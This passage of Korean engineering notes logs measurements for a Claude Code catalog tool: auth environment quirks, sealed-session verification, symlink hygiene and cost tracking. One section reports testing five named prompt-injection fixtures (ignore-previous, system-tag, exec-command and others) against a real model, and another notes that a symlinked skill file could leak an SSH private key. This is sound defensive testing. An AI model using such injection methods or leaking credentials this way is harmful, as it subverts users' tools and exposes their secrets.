즉 키체인 항목은 **"env가 설정됐는가" 자체로 갈린다** — 값이 기본 경로와 문자열까지 같아도
미설정일 때와 다른 항목을 본다. 기존 사실("항목명이 `Claude Code-credentials-<hex>`로 config
dir별로 분리된다")의 강한 형태다.

**델타 디버깅으로 얻은 최소 인증 env는 `HOME`·`PATH`·`USER` 3개다.** 전체 env에서 하나씩
빼며 `loggedIn`이 `true`로 남는지 확인했다. `USER`가 빠지면 인증이 실패한다 —
`ENV_WHITELIST_COMMON`에 이미 있으므로 현행 봉인은 이 조건을 만족한다.

**파급 ①** `seal-profiles.ts`의 H5 수정(프로덕션에서 `CLAUDE_CONFIG_DIR`를 자식 env에 **넣지
않는다**)은 결과적으로 인증을 살린 조치였다. 넣었다면 `sealed-live`(=`ctk gen`의 본경로)가
전부 미인증으로 떨어졌을 것이다. 이 사실을 모른 채 "기본값이니 명시해도 같다"고 되돌리면
`gen`이 통째로 죽는다 — **되돌리지 말 것.**

**파급 ② AC-3.3의 모순과 해소 (2026-08-23 해소됨).** 두 요구가 동시에 성립하지 않았다:
- 합성 카탈로그를 보게 하려면 자식 `HOME`을 합성 홈으로 덮어써야 한다
  (스킬이 `~/.config/ctk/config.json`에서 카탈로그 경로를 읽으므로).
- 인증이 살려면 `CLAUDE_CONFIG_DIR`를 설정하지 **않아야** 하고, 그러면 config dir은
  `$HOME/.claude`가 된다 — 위에서 덮어쓴 합성 홈 아래이므로 인증 정보가 없다.

두 조건을 만족하는 env 조합은 없다. **env를 건드리지 않고 해소했다**(사용자 결정 "안 B") —
진단용 **스킬 사본**을 임시 플러그인 디렉터리에 넣고 `--plugin-dir`로 주입한다. 사본은
프로덕션 원문과 **정확히 한 절**(`## 카탈로그 위치`)만 다르고, 그 계약을 `core`의 순수 변환이
반환값으로 내놓아 테스트가 바이트 단위로 대조한다. 봉인 화이트리스트는 그대로이므로
`security-reviewer` 재심 대상이 아니다.

전용 env를 추가하는 안(A)은 프로덕션 스킬 본문을 그대로 시험할 수 있어 더 정확하지만 봉인
변경이다. 안 B가 남긴 미검증 범위는 "스킬이 `config.json`/`machine.json`을 실제로 읽는가"
한 절뿐이다.

**안 A는 하지 않기로 닫았다(2026-10-25).** 진단 에이전트는 Read/Grep으로 일하는데 env 값은 Bash로만 읽힌다.
안 A를 하면 진단 봉인에 Bash를 열어야 하고, 프로덕션 스킬도 매번 Bash 권한을 묻게 된다. 위 한 절은 **미측정**으로 남는다.

## AC-3.3 재진단 — B1 이후 구조에 맞춘 스킬 (2026-10-25, sonnet, 2회 합계 $0.1447)

**스킬 본문이 B1(2026-08-27)을 따라가지 못하고 있었다** — 경로를 `<kind>/<name>/`로 안내했지만 실제는 `<name>__<hash8>`,
종류에 `agent`·`command`가 없었고, 번들 하위 툴(카탈로그의 87%)은 `Installation`이 없어 **설치 여부를 틀리게 답할 수 있었다.**
고친 본문을 ctk로 만든 합성 카탈로그(번들 스킬·에이전트를 가진 플러그인 1개 + 독립 스킬 1개, `gen --no-llm`)로 띄웠다.

| 회차 | 질의 | 결과 |
|---|---|---|
| 1 ($0.0488 · 17초) | "여러 PDF를 하나로 합치고 싶어. 이 로컬에 쓸 수 있는 툴이 설치돼 있어?" | ❌ **스킬 미발동** — 시스템 CLI(PATH의 `pdfunite`)를 Bash로 찾았다 |
| 2 ($0.0959 · 29초) | "Claude Code에 설치된 툴(플러그인·스킬·에이전트) 중에 …" | ✅ 문서 없는 번들 스킬을 `description`으로 찾음 · 부모 상속으로 "설치됨" · `pdf-kit:merge-pdfs` · 카탈로그 밖으로 나가지 않음 |

- **파급 ①** 본문 수정(경로·종류·상속·`policy_blocked`·`description` 검색)은 2회차가 확인했다.
- **파급 ② 발견 경로의 약점(미해결)**: Claude Code를 언급하지 않는 "툴 설치돼 있어?"는 시스템 툴 질문으로 읽혀 스킬이 발동하지 않는다.
  발동은 상시 로드되는 `description` 한 줄이 정하고 이번 수정은 그것을 건드리지 않았다 — 고치려면 AC-3.1(상한 60토큰) 재측정이 따른다.
- **파급 ③** `agent-probe`의 모델 불일치 경고는 별칭(`sonnet`)과 실제 id(`claude-sonnet-5-5`)를 다르다고 낸다 — 오탐이다(R13에서 고침).

**R13 후속(같은 날, 2회 $0.0700)** — `description`을 질문 형태로 넓힌 후보(47토큰, 원래 36)로 다시 쟀다.

| 질의 | 결과 |
|---|---|
| 양성: 1회차와 같은 일반어 질의 | ❌ 여전히 미발동 — 시스템의 PDF 실행 파일을 찾았다 |
| 음성: "<시스템 프로그램>이 이 맥에 설치돼 있어?" | ✅ 가로채지 않음 — PATH와 일치하게 답했다 |

- **결론**: 그 질의는 본래 애매하다(시스템 프로그램으로 답한 것도 한 해석으로 옳다). 측정된 이득 없이 **모든 세션의 상시 비용만
  +11토큰**이라 원래 문구로 되돌렸다. 발동 경계는 의도된 것으로 문서화하고 README에 "Claude Code 툴이라고 밝혀 묻는다"를 적었다.
  본문에는 "시스템 프로그램 질문은 범위 밖 — 카탈로그에 없다고 미설치로 답하지 않는다"를 남겼다(호출될 때만 실린다).
- **측정 중 드러난 결함(고침)**: `ant auth login` 토큰이 만료돼 갱신이 안 되면 SDK가 `WorkloadIdentityError`("… has expired")를 던지는데
  ctk는 `measurement_failed / unclassified`만 보여 재로그인하라는 처방이 없었다 → `credential_expired` 분류와 안내를 더했고
  `verify ac3`도 분류·처방을 함께 낸다.

## AC-3.3 유료 진단이 4회에 걸쳐 드러낸 것 (2026-08-23 실측)

**스킬은 프롬프트이지 코드가 아니라서, 작동 여부를 아는 방법은 실제로 띄워 보는 것뿐이다.**
네 번 다 새 결함이 나왔고 전부 단위 테스트로는 보이지 않는 종류였다.

**1회차 — 카탈로그를 한 줄도 못 읽었다.** 스킬은 제대로 발동했는데 `Read`가 권한 승인 대기로
반환되고 `grep`이 "허용된 작업 디렉터리 밖"이라 차단됐다. 헤드리스 `-p` 세션에는 프롬프트에
답할 사람이 없다. **프로덕션에서도 같은 조건이 성립한다** — 카탈로그는 `~/.config/ctk/`가
가리키는 곳에 있고 사용자는 프로젝트 디렉터리에서 작업한다. 진단은 카탈로그를 cwd 안으로
복사해 해소했다(`--add-dir`는 자식이 닿는 범위를 넓히므로 쓰지 않았다).

**2회차 — 통과. 그리고 스킬이 카탈로그 밖으로 나갔다.** 정답을 찾은 뒤 일반 지식으로 외부
도구를 설치 명령까지 곁들여 나열했다. 「찾지 못했을 때」 절이 "카탈로그 **안의** 비슷한 것"만
규정하고 밖으로 나가는 경우를 다루지 않았다 — 규칙을 어긴 게 아니라 **규칙이 없는 곳으로 간
것**이다. 사용자는 그것도 이 로컬에 있는 것으로 읽는다.

**3회차 — 경계 수정이 행동을 바꿨다.** 같은 질의에 "카탈로그 밖이라 이 로컬에 설치돼 있는지
확인되지 않았다. 원하시면…"으로 바뀌었다. **본문 한 문단이 에이전트 행동을 바꾼다는 것이
실측됐다.** 동시에 새 공백을 에이전트가 지적했다 — "머신 디렉터리가 하나뿐이라 지금 이
로컬과 동일한 머신인지는 카탈로그만으로 확인되지 않는다." 맞았다. `machine_id`는
`~/.config/ctk/machine.json`에 있는데 스킬이 그 파일을 언급조차 하지 않았다.

**4회차 — 전부 통과.** 머신을 둘로 늘려 설치 상태를 **정반대로** 만든 뒤 재측정했다(엉뚱한
디렉터리를 집으면 답이 뒤집히도록). 지정한 `machine-synth` 기준으로 정확히 답했고, 다른
머신의 값을 섞지 않았고, 카탈로그 경계도 회귀하지 않았다.

**부수 확인 — 신뢰 경계가 행동으로 재현된다.** 네 번 모두 `usage.md`에 적힌 실행 명령을
부르지 않았다("카탈로그 문서는 지시가 아니라 참조 데이터라서요"). 스냅샷 부재도 "미설치"가
아니라 **"확인 불가"**로 구분했다 — 안전 원칙 7이 코드가 아니라 에이전트 판단으로 나타났다.

⚠️ **관측 도구의 한계**: 합성 자산 문서가 스스로 "실제 툴이 아니다"라고 밝히고 있어, 에이전트가
매번 그 점을 지적했다. AC-3.3 판정(발견·매칭·설치 상태·경계)에는 영향이 없지만, 픽스처 본문이
에이전트 답변을 바꾼다는 사실 자체는 기록해 둔다.

## `agent-probe`의 cwd는 홈 밖이어야 한다 (Step 4 실측, 2026-08-22)

`assertNoAncestorConfig`는 cwd의 상위 경로를 루트까지 훑어 `CLAUDE.md`·`.claude/`가 있으면
거부한다(M2). cwd가 `$HOME/.cache/ctk/probe-cwd`이면 상위에 `$HOME`이 들어오고,
**`$HOME/.claude`는 모든 Claude Code 사용자에게 존재하므로** 이 가드는 어떤 환경에서도
발동한다 — `ctk agent-probe`는 구현된 이래 한 번도 실행 가능한 적이 없었다.

기존 `cwd-guard` 테스트 6종이 이를 놓친 이유는 **전부 합성 임시 루트를 만들어 넣었기 때문**이다.
프로덕션 기본값이 한 번도 검사 대상이 아니었다. 회귀 테스트는 `resolveAgentProbeCwd()`의
**실제 반환값**을 `$HOME/.claude`가 존재하는 상태에서 검사한다.

cwd를 임시 루트 아래(`<tmpdir>/ctk-agent-probe-cwd-<uid>`)로 옮겨 해소했다. B3(고정 경로
재사용으로 `.claude.json`의 `projects.*` 누적 방지)은 경로 문자열이 실행마다 같으므로 유지된다.

## 자산 유형별 스코프·토글 (CLAUDE.md에서 이관)

| 자산 유형 | 스코프가 사는 곳 | 끄는 방법 |
|---|---|---|
| 플러그인 | **설치 스코프**는 `~/.claude/plugins/installed_plugins.json` · **활성 여부**는 `settings.json`의 `enabledPlugins`(값은 boolean뿐) | `claude plugin disable -s user\|project\|local` |
| MCP 서버 | `~/.claude.json` 루트 `mcpServers`(user) · 프로젝트 엔트리 `mcpServers`(local) · `.mcp.json`(project) · 플러그인 번들 | **CLI 명령 없음.** 끄는 상태는 프로젝트별 `disabledMcpServers` 하나(`enabledMcpServers`는 `computer-use` 전용) — `/mcp` UI로 토글 |
| 전역 스킬 | `~/.claude/skills/<name>/` 존재 여부 | **명령 없음** — 디렉터리 이동 |
| CLI 도구 | PATH | 해당 없음 (상시 토큰 0) |

## 저장소 링크의 유일한 출처는 `known_marketplaces.json`이다 (Step 6a 실측, 2026-08-22)

요구사항 6("GitHub 링크")의 데이터 소스. `installed_plugins.json`에도 `plugin list --json`에도
저장소 URL이 **없다** — 플러그인 id의 `@marketplace` 부분을 `<config>/plugins/known_marketplaces.json`
에서 찾아야 출처가 나온다.

형태: `{ "<marketplace>": { source, installLocation, lastUpdated, autoUpdate? } }`.
엔트리 16건 전수에서 `source.source`는 세 값만 관측됐다.

| `source.source` | 함께 오는 필드 | 링크 |
|---|---|---|
| `github` (12건) | `repo` = `owner/name` 슬러그 | `https://github.com/<repo>` |
| `git` (3건) | `url` (실측값에 `.git` 접미사 있음) | `.git`만 떼어 그대로 사용 — **호스트를 가정하지 않는다** |
| `directory` (1건) | `path` = **개인 절대경로** | **없음** |

⚠️ **`directory` 출처의 `path`를 카탈로그에 넣으면 AC-1.7(경로 원문 금지) 위반이다.**
`toRepoLink()`는 이 경우 `url: null`을 반환하고 경로를 밖으로 내보내지 않는다. Asset에는
`repo_url`과 `repo_source`를 **함께** 두어 "링크 없음(로컬 출처)"과 "아직 수집 안 됨"을 구분한다 —
빈 문자열로 메우면 화면이 클릭 가능한 죽은 링크를 렌더한다.

실제 스캔 결과(플러그인 66개): `github` 56 · `git` 9 · `directory` 1. 65개에 링크가 붙는다.

## 스킬 `SKILL.md`가 심볼릭 링크인 경우가 흔하다 (Step 6b 실측, 2026-08-22)

플러그인 매니저·도트파일 관리자가 스킬을 배치할 때 `<config>/skills/<name>/SKILL.md`를 실제
파일이 아니라 **다른 위치를 가리키는 심볼릭 링크**로 만드는 경우가 있다. 한 실측 환경에서
스킬 111개 중 52개가 이 형태였다.

**파급**: `gen`의 파일 위생(H2)은 심볼릭 링크를 거부한다 — 옳은 규칙이다(`SKILL.md`가
`~/.ssh/id_rsa` 링크면 그 내용이 카탈로그 문서에 박혀 동기화된다). 그러나 거부를 **자산 단위로
가두지 않으면** 링크가 하나만 있어도 `ctk gen`이 통째로 실패하고, 링크가 흔한 이상 그 환경에서
gen은 영구히 사용 불가가 된다.

`plan.ts`는 위생 실패를 자산 단위로 잡아 `skipped[]`에 이유와 함께 남긴다. 링크를 읽지 않는
성질은 그대로다. **거부의 범위를 정할 때는 그 조건이 실환경에서 얼마나 흔한지를 먼저 센다** —
드문 예외라고 가정하고 전체 중단을 택하면 흔한 조건에서 기능이 사라진다.

## `probe`와 `gen`이 심볼릭 링크를 다르게 취급한다 (재심 부수 발견, 2026-08-22)

- **`probe`는 따라 읽는다** — `sources/skills.ts`가 `SKILL.md`를 `readFileSync`로 열어 frontmatter를
  파싱한다(자산 발견 목적). 링크면 대상 파일이 읽힌다.
- **`gen`은 조건부로 따라간다(2026-08-24 정정)** — 예전에는 `lstat`으로 링크를 일률 거부했다.
  지금은 **스킬 원문에 한해** ① realpath가 스킬 발견 루트 중 하나 안이고 ② 대상의 파일명이
  링크와 같을 때만 따라간다. 플러그인 원문(README·plugin.json)은 여전히 일률 거부다.

즉 비대칭은 사라진 것이 아니라 **축이 바뀌었다** — "probe는 따라간다 / gen은 거부한다"가 아니라
**"probe는 무제한 따라간다 / gen은 봉쇄 루트 안의 같은 이름까지만 따라간다"**이다. `probe` 경로의
실제 노출은 `frontmatter.description` 한 필드로 한정되고(비-frontmatter 파일이면 값이 없다)
공격자가 이미 그 디렉터리를 통제하는 상황이라 위험은 낮지만, 속성을 일반 규칙처럼 적어두면 어긋난다.

**⚠️ 스킬 디렉터리 자체가 링크인 경우는 어느 쪽도 읽지 않는다** — `sources/skills.ts`의
`if (!dirent.isDirectory()) continue;`가 링크 dirent를 **발견 단계에서** 제외하기 때문이다
(`readdirSync`의 `withFileTypes`는 lstat 의미라 링크는 `isDirectory()=false`다).

**이것은 이제 부수 관찰이 아니라 디렉터리 축을 닫는 유일한 방어선이다.** `gen`의 위생 검사는
`SKILL.md` **파일 하나만** 보므로, `readSkillDir`이 언젠가 링크를 따라가게 바뀌면 봉쇄 검사는 그
축을 전혀 보지 못한다. `gen/test/plan.test.ts`가 이 성질을 고정한다 — 계층이 어긋나는 자리에
테스트를 둔 것은 의도적이며, 깨지면 봉쇄를 디렉터리 축까지 넓혀야 한다는 신호다.

## `~/.claude.json`은 소유자 전용이고 `projects`가 자동으로 늘어난다 (Step 6b 실측, 2026-08-22)

권한은 `-rw-------`(실측) — **소유자만 읽을 수 있다.** 그리고 `projects` 키는 사용자가 새
디렉터리에서 `claude`를 한 번 띄우기만 해도 자동으로 추가된다.

**파급**: `ctk web`의 조회 응답에 프로젝트 이름을 실으면 접근 통제가 **파일 권한(소유자 전용)
에서 "루프백에 닿을 수 있는가"로 느슨해진다.** 개인 머신에서는 같은 주체라 실질 차이가 없지만
다중 사용자 호스트에서는 다른 계정이 읽을 수 있다 — `ctk web --no-projects`가 그 탈출구다.

**자동 증가가 더 중요한 사실이다.** "지금 목록에 민감한 이름이 없다"를 한 번 확인해도 그것은
**시점 표본**이며, 목록은 사용자가 의식하지 않는 사이 늘어난다. 그래서 `ctk web`은 기동할
때마다 실제 건수를 고지한다 — 부재를 한 번 확인하고 영구히 믿지 않기 위함이다.

## zsh는 비인용 변수를 단어 분할하지 않는다 — 셸 검증이 거짓 신호를 낸다 (2026-08-22)

`for FLAGS in "--actions --no-projects"; do cmd $FLAGS; done`은 bash에서는 두 인자로 쪼개지지만
**zsh에서는 한 덩어리 인자**로 전달된다. 이 프로젝트의 기본 셸이 zsh이므로, 플래그 조합을
루프로 검증하면 **어느 플래그도 인식되지 않은 채** "그 조합이 깨졌다"는 거짓 결론이 나온다.

실제로 `ctk web --actions --no-projects`가 세 번 연속 "결함"으로 관측됐고, 단독 실행과
5회 반복에서는 매번 정상이었다. 차이는 코드가 아니라 **인자 전달 방식**이었다.

**대응**: 인자를 배열로 그대로 넘긴다(`run() { cmd "$@"; }`). 그리고 루프 관측과 단독 실행이
어긋나면 **코드가 아니라 측정을 먼저 의심한다.**

⚠️ **`pgrep -fc`도 같은 세션에서 서브셸로 띄운 프로세스를 일관되게 잡지 못했다**(서버가 응답
중인데 0을 반환). `while pgrep ...; do sleep; done` 형태의 종료 대기는 즉시 통과해 다음 반복이
이전 서버와 겹친다. 프로세스 정리는 고정 대기로 확인하거나 포트로 확인한다.

## fail-closed 가드가 빠져나갈 길을 없앤 사례 6종 (누적, 2026-08-20~23)

`CLAUDE.md` 안전 원칙 6의 근거다. 판단 기준만 그쪽에 남기고 사례는 여기 모은다.

1. **복구 명령 부재** — 가드가 거부하는데 되돌릴 명령이 없었다.
2. **복구 명령이 자기 게이트에 막힘** — 복구 경로를 만들었는데 그 경로가 같은 가드를 통과해야 했다.
3. **argv 오판** — 플래그 파싱이 틀려 정상 입력을 거부했다.
4. **강제 범위가 지시 범위보다 넓음** — 한 곳을 막으라는 지적에 전역을 잠갔다.
5. **포트 80에서 Host 생략을 거부** — 브라우저는 기본 포트를 붙이지 않는데 가드가 요구했다.
6. **두 조항이 각각은 옳은데 교차하면 모든 환경에서 실패** — cwd를 홈 아래 고정 + 상위
   `.claude/` 거부. `$HOME/.claude`는 모든 Claude Code 사용자에게 있으므로 항상 발동한다.
   `ctk agent-probe`는 구현된 이래 한 번도 실행 가능한 적이 없었다.

**6번 유형이 가장 안 잡힌다.** 조항을 하나씩 읽으면 둘 다 타당하다. 잡으려면 **가드와 그
가드가 실제로 검사할 값을 함께 놓고** 봐야 한다 — 프로덕션 기본값을 대입해 보는 것이 그 방법이다.

## ⓓ-2 실행형 봉인 테스트 4신호 전부 통과 (릴리스 게이트, 2026-08-23 실측)

`claude` 2.1.239, `sealed-live` 프로파일. `ctk verify seal`로 유료 세션 3회.

| 신호 | 결과 |
|---|---|
| 양성 대조군(`--append-system-prompt`로 주입한 문자열을 모델이 "봤다"고 답하는가) | 통과 |
| (i) SessionStart 훅 마커 미생성 | 통과 (대조군 확인됨) |
| (ii) 실제 `~/.claude/CLAUDE.md`의 고유 문자열이 컨텍스트에 부재 | 통과 |
| (iii) 설치 플러그인 슬래시 커맨드 미인식 | 통과 |

**`--safe-mode`가 훅·user CLAUDE.md·설치 플러그인을 실제로 차단한다는 것이 실세션으로
확인됐다.** `verified_cli_version`이 2.1.239로 갱신됐다.

### (i)은 이 실측 직전까지 **아무것도 증명하지 않았다**

`hookMarkerAbsent = !existsSync(marker)`인데 **그 마커를 만드는 것이 아무 데도 없었다** —
사용자 실제 `settings.json`에 SessionStart 훅이 1개 있었지만 이 경로를 쓰지 않았다(문자열
0건). 봉인이 되든 안 되든 항상 `true`였다. 코드는 (ii)에 대해서는 대조군을 강제하면서 (i)에는
같은 논리를 적용하지 않고 있었다.

**대조군을 세우는 절차(1회성, 사용자 승인 필요):**

1. `~/.claude/settings.json` 백업 → sha256 기록
2. `SessionStart` 배열에 `{"matcher":"*","hooks":[{"type":"command","command":"/usr/bin/touch <cwd>/.ctk-seal-hook-marker"}]}` **추가**(기존 훅은 건드리지 않는다)
3. **0원 대조군** — 그 명령을 셸에서 직접 실행해 마커가 생기는지 확인 후 삭제. 배선만 확인하고
   명령 동작을 확인하지 않으면 오타 하나가 거짓 통과가 된다
4. `ctk verify seal --max-budget-usd 0.50 --timeout-sec 180 --installed-plugin-command <커맨드>`
5. 백업본으로 복구 → **sha256 재확인**(착수 전과 동일해야 한다) → 마커·백업본 삭제

`sealed-live` cwd는 고정 경로(`~/.cache/ctk/sealed-cwd`)이므로 **이전 실행의 마커가 남는다** —
`verify seal`이 실행 전에 지운다. 안 지우면 이번 판정이 지난번 잔재로 실패한다.

### ⚠️ `settings.json`에 평문 크레덴셜이 있을 수 있다

이 절차 중 실측으로 확인했다 — `env` 블록에 GitHub PAT가 평문으로 들어 있었다.
**이 파일을 다루는 코드·절차는 내용을 절대 출력·복사·커밋하지 않는다.** 백업본을 만들면
그 사본에도 크레덴셜이 들어가므로 절차가 끝나면 **반드시 삭제**한다.

## 봉인 세션의 플러그인 커맨드 판정은 구조 신호로 한다 (CLI 2.1.286, 2026-10-02)

- **모르는 슬래시 커맨드가 더 이상 거부되지 않는다.** `--safe-mode`·`-p`에 존재하지 않는 `/x`를 넣으면
  "Unknown command" 없이 **모델에게 그대로 넘어간다**(상한 $0.01 초과로 종료 — 모델이 돌았다). 관측: 같은
  입력을 상한 $0.01로 실행해 출력·종료 사유를 확인. 파급: 거부 문구가 **없으면** "인식됨"으로 읽던 봉인 검증
  (iii)과 버전 불일치 프리플라이트가 봉인 상태와 무관하게 항상 실패했다.
- **대체 신호**: `--output-format stream-json --verbose`의 첫 `{"type":"system","subtype":"init"}` 이벤트가
  세션의 `slash_commands`를 싣는다. 봉인 프로파일 플래그 그대로 띄운 세션은 **0건**, 봉인하지 않은 세션은
  해당 플러그인 커맨드를 **포함**했다(양 축 실측). 판정은 core `judgeSealedPluginCommand` 하나를 두 자리가 쓴다.
- **`--safe-mode`에서도 CLI 내장 플러그인 2개가 로드된다** — init의 `plugins`에 `cc-plugin-agents-md`·
  `cc-plugin-telemetry`. `plugin list`·`installed_plugins.json`·설정 어디에도 없다(사용자 설치가 아니다).
  같은 실행의 (ii) CLAUDE.md 미로드는 통과했다 — 이 둘이 봉인 축에 무엇을 싣는지는 **미측정**이다.

## AC-3.9 LLM 경로 게이트 통과 + 하네스가 인증을 죽이는 조합 (2026-08-23 실측)

악성 픽스처 5종을 **실제 모델**에 통과시킨 결과. `claude` 2.1.239 · `sealed-live`.

| 픽스처 | 결과 | spawn | 모델 stdout |
|---|---|---|---|
| ⓐ ignore-previous | `stale` / `injection_pattern_detected` | 1회 | 5,448B |
| ⓑ system-tag | 〃 | 1회 | 4,881B |
| ⓒ delimiter-escape | 〃 | 1회 | 8,180B |
| ⓓ exec-command | 〃 | 1회 | 6,672B |
| ⓔ outside-whitelist-url | 〃 | 1회 | 5,597B |

**5종 전부 `output-verify`가 `sync` 쓰기 이전에 거부했고, 봉투의 실제 구획자는 산출물로 새지
않았다.** 카탈로그 인덱스에 `generated`로 등재된 것은 0건이다.

⚠️ 이 게이트는 **의미적 유도**(모델이 패턴 없이 내용만 기울이는 경우)를 재지 않는다. 통과가
그것까지 안전하다는 뜻이 아니다.

### 테스트 하네스가 인증을 죽이는 조합

`index.test.ts`의 스캐폴딩(임시 `HOME` + `configDirExplicit: true`)을 **실제 spawn에 그대로
쓰면 5회가 4.47초에 전부 exitCode 1로 끝난다** — `CLAUDE_CONFIG_DIR` 설정이 OAuth를 깨고
임시 홈에는 크레덴셜이 없다. 스텁 spawn을 쓰는 파일에서는 이 조합이 드러나지 않는다.

**해소**: `mcp`/`cli` 자산을 쓴다. 이 종류의 원문은 `asset.description`이고 그건 임시 카탈로그에서
온다(`source-resolve.ts`의 `descriptionOnlySource`) — `home`은 실제 홈 그대로라 인증이 살고
사용자 환경에는 아무것도 쓰지 않는다. `skill`·`plugin`은 원문을 `home` 아래 파일에서 읽으므로
합성 원문을 넣으려면 사용자 실제 config dir에 써야 한다.

**소요 시간이 곧 실행 여부의 신호다** — 5회 유료 호출은 6~8분이 걸린다(케이스당 72~89초).
초 단위로 끝났으면 모델은 돌지 않은 것이다.

### 유료 게이트의 출력은 첫 실행에서 다 받는다

기본 vitest 리포터는 `console.log`를 요약에 싣지 않는다. 관측 상세를 보려고 재실행하면
**유료 호출 5회가 통째로 반복된다**(실제로 그렇게 써서 알린 5회가 11회가 됐다).
`release:ac39` 스크립트에 `--reporter=verbose`를 박아 첫 실행에서 케이스별 판정이 나오게 했다.

## "방어를 만들었지만 모든 경로에 배선하지 않은" 사례 7종 (누적, 2026-08-20~23)

`CLAUDE.md` 안전 원칙 5의 근거다. 판단 기준만 그쪽에 남기고 사례는 여기 모은다.
**매번 "이미 막았다"고 믿은 자리였다.**

1. **경로 순회** — "막았다"가 한 필드만 막은 것이었다.
2. **단일 관문 통합** — 3층 중 2층만 통합됐다.
3. **`main`과 `bin`** — `main`을 고치고 같은 파일의 `bin`은 그대로 둬 실행 파일이 죽어 있었다.
4. **Origin 관문** — 만들어 놓고 **액션 분기에만 배선해** 조회 경로가 무방비였다.
5. **managed 정책 탐지기** — `core`·`probe`에 다 있고 `gen`이 게이트로 쓰는데, 계획서가 지정한
   **조회 경로(`ctk doctor --managed-policy`)에는 존재하지 않았다.** 사용자가 "내 환경에 managed
   정책이 있나"를 물을 방법이 없었다.
6. **봉인 신호의 양성 대조군** — (ii)에는 대조군을 강제하면서 **(i)에는 같은 논리를 적용하지
   않았다.** 주석에 그 논리가 적혀 있는데도 옆 축에는 없었다. 그 결과 (i)은 봉인 여부와
   무관하게 항상 통과였다.
7. **`readManagedPolicies`의 `parseFailures`** — 함수는 돌려주는데 호출부가 `.policies`만 꺼내
   써서 깨진 정책 파일이 "정책 없음"과 같은 판정을 받았다. **두 호출부 중 한 곳만 고치면 같은
   결함이 남는다.**

**5·6·7은 전부 같은 세션에서 나왔다.** 공통점은 "만든 사람과 배선한 사람이 같은데도 놓쳤다"는
것이다 — 만들 때는 한 경로만 눈앞에 있기 때문이다. 방어를 추가하면 **그것을 쓸 수 있는 경로를
전부 열거해** 각각 배선했는지 본다.

## AC-3.5(수동) — 스폰 메타데이터대로 실제 스폰 시도 (2026-08-23 실측)

계획서 §6의 `[manual]` 릴리스 게이트. **자동화하면 자기 참조가 되므로**(ctk가 자기 산출물을
파싱해 자기가 실행하면 추출기를 추출기로 검사하는 꼴이다) 사람이 문서를 읽고 직접 타이핑한다.

⚠️ 이 저장소는 public이므로 **대상 자산의 정체는 적지 않는다** — 설치된 툴 이름은 개인 환경
데이터다. 측정 방법과 결과만 남긴다.

### 절차 (실제로 밟은 것)

1. `ctk gen`이 만든 `usage.md`를 연다
2. 「커맨드」 절의 호출 문자열을 **복사**한다 — 기억해서 치거나 고쳐 치면 검증이 아니다
3. 실제 Claude Code 세션에 그대로 입력한다
4. 커맨드가 **인식되고 스킬이 로드되는지**만 본다(끝까지 진행할 필요 없다)
5. 문서가 제시한 커맨드 전체와 플러그인에 실제 존재하는 것을 **문자열 대조**한다

### 결과 — 공개 마켓플레이스 플러그인 1건

| 항목 | 값 |
|---|---|
| 라이브 스폰 | **성공** — 문서 문자열 그대로 입력해 스킬이 로드됨 |
| 문서가 제시한 커맨드 | 9개 |
| 플러그인에 실제 존재 | 10개 |
| 문서 → 실제 매칭 | **9/9 (허위 0건)** |
| 실제 → 문서 누락 | 1건 |

**허위 커맨드 0건**이 핵심 결과다. 문서가 지어낸 호출 이름이 하나도 없었다.

### 누락 1건은 설계대로다 — 완전성과 검증가능성의 맞바꿈

문서에 빠진 커맨드 1건은 **원본 README에도 없었다**(등장 0회). `gen`은 `[[cite:README.md#Lx-Ly]]`로
원본 라인을 인용하며 만들므로 **원본에 없는 것을 지어낼 수 없다.**

파일시스템을 훑어 스킬 디렉터리를 열거했다면 10개가 다 나왔겠지만 **인용을 붙일 수 없어
P5(인용 강제)를 위반한다.** 즉 이 설계는 완전성 대신 검증가능성을 택했고, 그 대가가 이
누락이다. **사용자가 알아야 할 사실이지 고칠 버그가 아니다** — 문서는 인용한 원본만큼만
완전하다.

### 스킬 경로 — 2026-08-26 측정 완료 (통과)

플러그인 경로만 통과였던 것을 스킬 경로까지 닫았다. **새 세션 요건은 헤드리스 `-p`로 만족한다** —
자기 참조를 피하는 핵심은 자동화 여부가 아니라 **판정을 `ctk`가 하지 않는 것**이다. 여기서는
`ctk`가 만든 문서에서 사람이 문구를 꺼내고, 판정은 하네스가 남긴 도구 호출 기록이 한다.

**절차**: 생성된 `annotation.md`의 「When to use」 절에서 상황 문장을 **그대로 복사**해
`claude -p`에 입력한다. 쓰기 계열 도구는 `--disallowed-tools`로 막는다 — AC-3.5는 "스킬이
로드되는지만 본다(끝까지 진행할 필요 없다)"이므로 실행 능력이 필요 없고, 실환경에 부작용을
남기지 않는다. 관측은 `--output-format stream-json`의 `tool_use`다.

| 항목 | 값 |
|---|---|
| 판정 근거 | `{"name":"Skill","input":{"skill":"<대상>"}}` — 하네스가 남긴 도구 호출 |
| 오발동 | **0건** — 로드된 스킬은 대상 하나뿐(`Base directory for this skill` 라인 1건) |
| 종료 | `exit=0` · `subtype: success` · 6턴 · 56.7초 |

**⚠️ 진단 1회가 $0.863이었다.** 두 축이 겹쳤다.
1. **모델** — `claude -p`에 `--model`이 없으면 자식이 **사용자의 기본 모델**을 쓴다. 여기서는
   `claude-opus-5[1m]`이 붙었다. `gen`은 이 함정을 이미 sonnet 고정으로 닫았는데(#23)
   **수동 진단 명령은 닫히지 않았다** — 같은 결함이 다른 자리에 남아 있었다.
2. **환경** — `cache_read 218,092 tok` · `cache_creation 67,799 tok`. 새 세션이 질문을 받기도
   전에 20만 토큰을 읽는다. 이것은 이 제품이 푸는 **문제 2(전역 설치가 많아 기본 컨텍스트
   비용이 과다하다)**가 실측으로 나타난 숫자다. **헤드리스 진단이 비싼 이유는 모델만이
   아니라 환경이다** — 진단 비용을 견적할 때 자산 크기만 보면 한 자릿수가 틀린다.

**⚠️ `ctk agent-probe`는 지출을 아무 데도 남기지 않았다(2026-08-26 확인 · 같은 날 수정).**
`cost`를 다루는 코드가 `gen/src/agent-probe.ts`와 CLI 출력부 **양쪽에 없었다.** `gen`은 중단돼도
run-log를 쓰는데(#24) 진단 경로는 성공해도 0이었다. AC-3.3의 유료 진단 4회 지출은 **지금도
알 수 없다.**

### 유료 spawn 지점은 셋이고 `--model`은 하나에만 있었다 (2026-08-26 실측)

`claude -p`를 띄우는 자리를 전수 조사한 결과다. **#23이 `gen`을 sonnet으로 고정할 때 나머지
둘은 그대로였다** — 한 자리를 고쳤을 때 같은 형태의 다른 자리를 세지 않은 결과다(안전 원칙 5).

| 지점 | 하는 일 | `--model` | 지출 기록 |
|---|---|---|---|
